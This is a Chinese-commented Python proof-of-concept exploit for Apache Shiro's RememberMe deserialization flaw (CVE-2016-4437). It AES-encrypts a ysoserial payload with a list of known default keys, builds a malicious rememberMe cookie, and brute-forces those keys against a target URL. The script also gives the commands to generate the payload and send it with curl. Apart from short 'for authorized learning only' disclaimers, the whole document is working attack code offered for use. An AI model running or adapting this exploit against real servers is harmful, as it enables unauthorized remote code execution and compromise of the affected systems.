#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Shiro-550 (CVE-2016-4437) Payload 生成器
======================================
Apache Shiro RememberMe 反序列化漏洞利用脚本

漏洞信息:
- CVE ID: CVE-2016-4437
- 漏洞名称: Apache Shiro RememberMe 反序列化漏洞
- 影响版本: Apache Shiro <= 1.2.4
- 默认密钥: kPH+bIxk5D2deZiIxcaaaA==

使用方法:
1. 首先使用 YSOSerial 生成反序列化 payload:
   java -jar ysoserial.jar CommonsCollections1 "calc.exe" > payload.ser

2. 使用本脚本加密:
   python shiro550-poc.py -f payload.ser -k "kPH+bIxk5D2deZiIxcaaaA=="

3. 发送 Cookie:
   curl -H "Cookie: rememberMe=<生成的payload>" http://target/

依赖安装:
   pip install pycryptodome requests

作者: 漏洞学习专用
警告: 仅用于授权的安全测试和学习！
"""

import sys
import base64
import uuid
import argparse
import requests
from Crypto.Cipher import AES

# Shiro 1.2.4 默认硬编码密钥 (Base64编码)
DEFAULT_KEY = "kPH+bIxk5D2deZiIxcaaaA=="

# 已知的其他默认密钥列表
KNOWN_KEYS = [
    "kPH+bIxk5D2deZiIxcaaaA==",  # Shiro 1.2.4 默认密钥
    "2AvVhdsgUs0FSA3SDFAdag==",  # 某些版本使用
    "4AvVhmFLUs0KTA3Kprsdag==",  # 另一常见默认密钥
    "3AvVhmFLUs0KTA3Kprsdag==",
    "wGiHplamyXlVB11UXWol8g==",
    "Z3VucwAAAAAAAAAAAAAAAA==",
    "U3ByaW5nQmxhZGUAAAAAAA==",
]


def pad(data):
    """PKCS7 填充"""
    block_size = 16
    padding = block_size - (len(data) % block_size)
    return data + bytes([padding] * padding)


def unpad(data):
    """PKCS7 去除填充"""
    return data[:-data[-1]]


def encrypt_aes_cbc(plaintext, key):
    """
    AES-CBC 加密
    Shiro 使用 AES-128-CBC，IV 随机生成并附加在密文前
    """
    # 生成随机 IV
    iv = uuid.uuid4().bytes
    
    # 创建 AES 加密器
    cipher = AES.new(key, AES.MODE_CBC, iv)
    
    # 填充并加密
    padded_data = pad(plaintext)
    encrypted = cipher.encrypt(padded_data)
    
    # IV + 密文
    return iv + encrypted


def decrypt_aes_cbc(ciphertext, key):
    """
    AES-CBC 解密
    """
    # 分离 IV 和密文
    iv = ciphertext[:16]
    encrypted = ciphertext[16:]
    
    # 解密
    cipher = AES.new(key, AES.MODE_CBC, iv)
    decrypted = cipher.decrypt(encrypted)
    
    # 去除填充
    return unpad(decrypted)


def generate_payload(payload_file, key_base64):
    """
    生成 Shiro RememberMe Cookie Payload
    
    Args:
        payload_file: YSOSerial 生成的 payload 文件路径
        key_base64: Base64 编码的 AES 密钥
    
    Returns:
        Base64 编码的 rememberMe Cookie 值
    """
    # 读取 payload
    with open(payload_file, 'rb') as f:
        payload = f.read()
    
    print(f"[+] 读取 payload 文件: {payload_file} ({len(payload)} 字节)")
    
    # 解码密钥
    key = base64.b64decode(key_base64)
    print(f"[+] 使用密钥: {key_base64}")
    print(f"[+] 密钥长度: {len(key)} 字节 (AES-128)")
    
    # 加密
    encrypted = encrypt_aes_cbc(payload, key)
    print(f"[+] 加密后长度: {len(encrypted)} 字节")
    
    # Base64 编码
    result = base64.b64encode(encrypted).decode()
    print(f"[+] Base64 编码后长度: {len(result)} 字符")
    
    return result


def test_key(target_url, key_base64, payload_file):
    """
    测试单个密钥是否有效
    """
    try:
        payload = generate_payload(payload_file, key_base64)
        
        cookies = {'rememberMe': payload}
        
        print(f"[*] 测试密钥: {key_base64}")
        print(f"[*] 目标 URL: {target_url}")
        
        response = requests.get(target_url, cookies=cookies, timeout=10)
        
        # 如果 rememberMe Cookie 被删除，说明密钥正确且反序列化执行了
        # 如果返回 rememberMe=deleteMe，说明解密失败 (密钥错误)
        if 'rememberMe=deleteMe' in response.headers.get('Set-Cookie', ''):
            print(f"[-] 密钥无效: {key_base64}")
            return False
        else:
            print(f"[+] 密钥可能有效: {key_base64}")
            return True
            
    except Exception as e:
        print(f"[-] 测试出错: {str(e)}")
        return False


def brute_force_keys(target_url, payload_file):
    """
    尝试已知密钥列表
    """
    print("[*] 开始密钥爆破...")
    print(f"[*] 密钥列表数量: {len(KNOWN_KEYS)}")
    
    for key in KNOWN_KEYS:
        if test_key(target_url, key, payload_file):
            print(f"[+] 找到有效密钥: {key}")
            return key
    
    print("[-] 未找到有效密钥")
    return None


def main():
    parser = argparse.ArgumentParser(
        description='Shiro-550 (CVE-2016-4437) Payload 生成器',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
示例用法:
  # 加密 payload
  python %(prog)s -f payload.ser
  
  # 使用指定密钥加密
  python %(prog)s -f payload.ser -k "kPH+bIxk5D2deZiIxcaaaA=="
  
  # 测试密钥是否有效
  python %(prog)s -f payload.ser -u http://target.com/
  
  # 爆破已知密钥
  python %(prog)s -f payload.ser -u http://target.com/ --brute
        '''
    )
    
    parser.add_argument('-f', '--file', required=True,
                        help='YSOSerial 生成的 payload 文件路径')
    parser.add_argument('-k', '--key', default=DEFAULT_KEY,
                        help=f'Base64 编码的 AES 密钥 (默认: {DEFAULT_KEY})')
    parser.add_argument('-u', '--url',
                        help='目标 URL 用于测试')
    parser.add_argument('--brute', action='store_true',
                        help='尝试所有已知默认密钥')
    parser.add_argument('-o', '--output',
                        help='输出 payload 到文件')
    
    args = parser.parse_args()
    
    # 打印 banner
    print('''
  ██████  ██░ ██  ██▀███   ▒█████    ██████  ██████  
▒██    ▒ ▓██░ ██▒▓██ ▒ ██▒▒██▒  ██▒▒██    ▒ ▒██    ▒ 
░ ▓██▄   ▒██▀▀██░▓██ ░▄█ ▒▒██░  ██▒░ ▓██▄   ░ ▓██▄   
  ▒   ██▒░▓█ ░██ ▒██▀▀█▄  ▒██   ██░  ▒   ██▒  ▒   ██▒
▒██████▒▒░▓█▒░██▓░██▓ ▒██▒░ ████▓▒░▒██████▒▒▒██████▒▒
▒ ▒▓▒ ▒ ░ ▒ ░░▒░▒░ ▒▓ ░▒▓░░ ▒░▒░▒░ ▒ ▒▓▒ ▒ ░▒ ▒▓▒ ▒ ░
░ ░▒  ░ ░ ▒ ░▒░ ░  ░▒ ░ ▒░  ░ ▒ ▒░ ░ ░▒  ░ ░░ ░▒  ░ ░
░  ░  ░   ░  ░░ ░  ░░   ░ ░ ░ ░ ▒  ░  ░  ░  ░  ░  ░  
      ░   ░  ░  ░   ░         ░ ░        ░        ░  
                                                      
   CVE-2016-4437 | Apache Shiro RememberMe 反序列化漏洞
   仅用于安全学习研究！
    ''')
    
    if args.brute and args.url:
        # 密钥爆破模式
        brute_force_keys(args.url, args.file)
    elif args.url:
        # 单密钥测试模式
        test_key(args.url, args.key, args.file)
    else:
        # 仅生成 payload 模式
        payload = generate_payload(args.file, args.key)
        
        print("\n" + "="*60)
        print("[+] 生成的 rememberMe Cookie 值:")
        print("="*60)
        print(payload)
        print("="*60)
        
        # 保存到文件
        if args.output:
            with open(args.output, 'w') as f:
                f.write(payload)
            print(f"\n[+] Payload 已保存到: {args.output}")
        
        # 打印使用示例
        print("\n使用示例:")
        print(f"curl -H \"Cookie: rememberMe={payload[:50]}...\" http://target/")


if __name__ == '__main__':
    main()
